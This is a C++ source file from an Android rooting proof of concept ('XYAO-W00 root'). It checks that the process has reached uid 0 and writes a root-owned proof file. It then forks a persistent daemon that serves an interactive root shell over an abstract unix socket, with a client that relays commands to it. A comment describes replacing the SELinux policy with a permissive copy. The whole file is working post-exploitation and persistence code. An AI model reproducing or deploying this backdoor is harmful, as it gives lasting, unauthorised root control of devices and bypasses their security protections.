// XYAO PoC 模式实现：权限查验 + 持久 root shell daemon（抽象 unix socket）
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <cstddef>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <poll.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <sys/stat.h>
#include <time.h>
#include "pocmodes.h"

static const char XYAO_SOCK_NAME[] = "xyao-rootshell";
extern char **environ;

// 阶段时间戳：与 dmesg 类似；t = 距计时的起点（main 开始），+ = 距上一阶段的增量。
static struct timespec g_step_t0;
static struct timespec g_step_prev;
static bool g_step_t0_set = false;
static bool g_step_prev_set = false;

static double xyao_seconds(const struct timespec &t) {
    return (double)t.tv_sec + (double)t.tv_nsec / 1e9;
}

void xyao_timing_begin() {
    clock_gettime(CLOCK_MONOTONIC, &g_step_t0);
    g_step_t0_set = true;
    g_step_prev_set = false;
}

void xyao_step(int i, int n, const char *name) {
    struct timespec now;
    clock_gettime(CLOCK_MONOTONIC, &now);
    if (!g_step_t0_set) xyao_timing_begin();
    const double t = xyao_seconds(now) - xyao_seconds(g_step_t0);
    const double prev = g_step_prev_set ? xyao_seconds(g_step_prev) - xyao_seconds(g_step_t0) : 0.0;
    fflush(stdout);
    printf("\n[XYAO-PROGRESS] (%d/%d) %s  [t=%.3fs, +%.3fs]\n", i, n, name, t, t - prev);
    fflush(stdout);
    g_step_prev = now;
    g_step_prev_set = true;
}

static int xyao_make_addr(struct sockaddr_un *su) {
    memset(su, 0, sizeof(*su));
    su->sun_family = AF_UNIX;
    su->sun_path[0] = '\0';              // abstract namespace
    strcpy(su->sun_path + 1, XYAO_SOCK_NAME);
    return (int)(offsetof(struct sockaddr_un, sun_path) + 1 + strlen(XYAO_SOCK_NAME));
}

static void xyao_dump_self_status() {
    FILE *f = fopen("/proc/self/status", "r");
    if (!f) { printf("[check] fopen(/proc/self/status): %s\n", strerror(errno)); return; }
    char line[512];
    while (fgets(line, sizeof(line), f)) {
        if (!strncmp(line, "Uid:", 4) || !strncmp(line, "Gid:", 4) ||
            !strncmp(line, "CapInh:", 7) || !strncmp(line, "CapPrm:", 7) ||
            !strncmp(line, "CapEff:", 7) || !strncmp(line, "CapBnd:", 7) ||
            !strncmp(line, "NoNewPrivs:", 11))
            printf("[check] %s", line);
    }
    fclose(f);
}

int xyao_check_permissions() {
    setvbuf(stdout, nullptr, _IONBF, 0);
    printf("===== XYAO-W00 root by @Hakuin123 | thanks to GhostLock @natsuu233 =====\n");
    printf("===== XYAO POC 权限查验 =====\n");
    printf("[check] getuid=%d geteuid=%d getgid=%d getegid=%d\n",
           (int)getuid(), (int)geteuid(), (int)getgid(), (int)getegid());
    xyao_dump_self_status();

    // SELinux enforcing 标志（读 sysfs）。注意：我们的 flow 把 policy 换成 permissive 副本后，
    // 这个标志仍可能显示 1 —— 它不是权限是否放行的充分判据。
    {
        int fd = open("/sys/fs/selinux/enforce", O_RDONLY);
        char b[32] = {0};
        if (fd >= 0) { ssize_t n = read(fd, b, sizeof(b) - 1); (void)n; close(fd); }
        printf("[check] /sys/fs/selinux/enforce = %s\n", b[0] ? b : "(read fail)");
    }

    // root-only 操作验证：在 /data/local/tmp 写一个文件并 chown root:root / chmod 0600
    const char *pf = "/data/local/tmp/xyao_poc_check.txt";
    int fd = open(pf, O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd >= 0) {
        char msg[128];
        int n = snprintf(msg, sizeof(msg), "xyao poc check uid=%d euid=%d\n",
                         (int)getuid(), (int)geteuid());
        ssize_t wn = write(fd, msg, (size_t)n); (void)wn;
        fsync(fd); close(fd);
        chown(pf, 0, 0); chmod(pf, 0600);
        struct stat st{};
        if (stat(pf, &st) == 0)
            printf("[check] proof file %s: uid=%d gid=%d mode=0%o size=%ld\n",
                   pf, (int)st.st_uid, (int)st.st_gid, (unsigned)st.st_mode & 07777, (long)st.st_size);
        else
            printf("[check] stat(%s) failed: %s\n", pf, strerror(errno));
    } else {
        printf("[check] open(%s) failed: %s\n", pf, strerror(errno));
    }

    int ok = (getuid() == 0 && geteuid() == 0);
    printf("XYAO_POC_CHECK: %s\n", ok ? "PASS (uid=0 euid=0)" : "FAIL (uid/euid != 0)");
    return ok ? 0 : 1;
}

void xyao_start_daemon_then_exit() {
    setvbuf(stdout, nullptr, _IONBF, 0);
    printf("[persist] forking root shell daemon ...\n");
    pid_t p = fork();
    if (p < 0) { printf("[persist] fork failed: %s\n", strerror(errno)); exit(1); }
    if (p > 0) {
        printf("[persist] daemon pid %d. 在 adb shell 里运行: /data/local/tmp/xyaw00-poc-shell --client\n", (int)p);
        fflush(stdout);
        _exit(0);
    }
    // child: long-lived root shell daemon
    setsid();
    signal(SIGCHLD, SIG_IGN);
    int dn = open("/dev/null", O_RDWR);
    if (dn >= 0) { dup2(dn, 0); dup2(dn, 1); dup2(dn, 2); if (dn > 2) close(dn); }

    int s = socket(AF_UNIX, SOCK_STREAM, 0);
    if (s < 0) _exit(2);
    struct sockaddr_un su;
    int slen = xyao_make_addr(&su);
    if (bind(s, (struct sockaddr *)&su, (socklen_t)slen) < 0) _exit(3);
    if (listen(s, 16) < 0) _exit(4);
    for (;;) {
        int c = accept(s, nullptr, nullptr);
        if (c < 0) { if (errno == EINTR) continue; _exit(5); }
        pid_t q = fork();
        if (q == 0) {
            close(s);
            dup2(c, 0); dup2(c, 1); dup2(c, 2);
            if (c > 2) close(c);
            setgid(0); setuid(0);
            execl("/system/bin/sh", "sh", "-i", (char *)nullptr);
            _exit(6);
        }
        close(c);
    }
}

int xyao_verify_main() {
    int rc = xyao_check_permissions();
    if (getenv("XYAO_ROOT_MGR_SETUP_FAILED"))
        printf("XYAO_ROOT_MGR: SETUP FAILED (root shell remains available)\n");
    if (rc == 0 && (getenv("XYAO_POC_SHELL") || getenv("XYAO_ROOT_MGR"))) xyao_start_daemon_then_exit();
    return rc;
}

void xyao_exec_self_verify() {
    char path[512];
    ssize_t n = readlink("/proc/self/exe", path, sizeof(path) - 1);
    if (n <= 0) { fprintf(stderr, "readlink /proc/self/exe: %s\n", strerror(errno)); exit(1); }
    path[n] = 0;
    char *argv[] = { path, (char *)"--verify", nullptr };
    execve(path, argv, environ);
    fprintf(stderr, "execve(%s) failed: %s\n", path, strerror(errno));
    exit(1);
}

int xyao_client_main(int argc, char **argv) {
    const char *cmd = nullptr;
    if (argc >= 4 && !strcmp(argv[2], "-c")) cmd = argv[3];

    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    if (fd < 0) { fprintf(stderr, "socket: %s\n", strerror(errno)); return 1; }
    struct sockaddr_un su;
    int slen = xyao_make_addr(&su);
    if (connect(fd, (struct sockaddr *)&su, (socklen_t)slen) < 0) {
        fprintf(stderr, "connect %s: %s (root daemon 没在跑? 先跑一次 PoC shell 模式)\n",
                XYAO_SOCK_NAME, strerror(errno));
        return 1;
    }

    if (cmd) {
        char buf[8192];
        int n = snprintf(buf, sizeof(buf), "%s\nexit\n", cmd);
        ssize_t w = write(fd, buf, (size_t)n); (void)w;
        for (;;) {
            char b[4096];
            ssize_t r = read(fd, b, sizeof(b));
            if (r <= 0) break;
            ssize_t wr = write(1, b, (size_t)r); (void)wr;
        }
        close(fd);
        return 0;
    }

    // interactive relay: stdin <-> socket
    struct pollfd pfd[2];
    pfd[0].fd = 0; pfd[0].events = POLLIN;
    pfd[1].fd = fd; pfd[1].events = POLLIN;
    for (;;) {
        int pr = poll(pfd, 2, -1);
        if (pr < 0) { if (errno == EINTR) continue; break; }
        if (pfd[1].revents & (POLLIN | POLLHUP)) {
            char b[4096];
            ssize_t r = read(fd, b, sizeof(b));
            if (r <= 0) break;
            ssize_t wr = write(1, b, (size_t)r); (void)wr;
        }
        if (pfd[0].fd >= 0 && (pfd[0].revents & POLLIN)) {
            char b[4096];
            ssize_t r = read(0, b, sizeof(b));
            if (r <= 0) { shutdown(fd, SHUT_WR); pfd[0].fd = -1; }
            else { ssize_t wr = write(fd, b, (size_t)r); (void)wr; }
        }
    }
    close(fd);
    return 0;
}
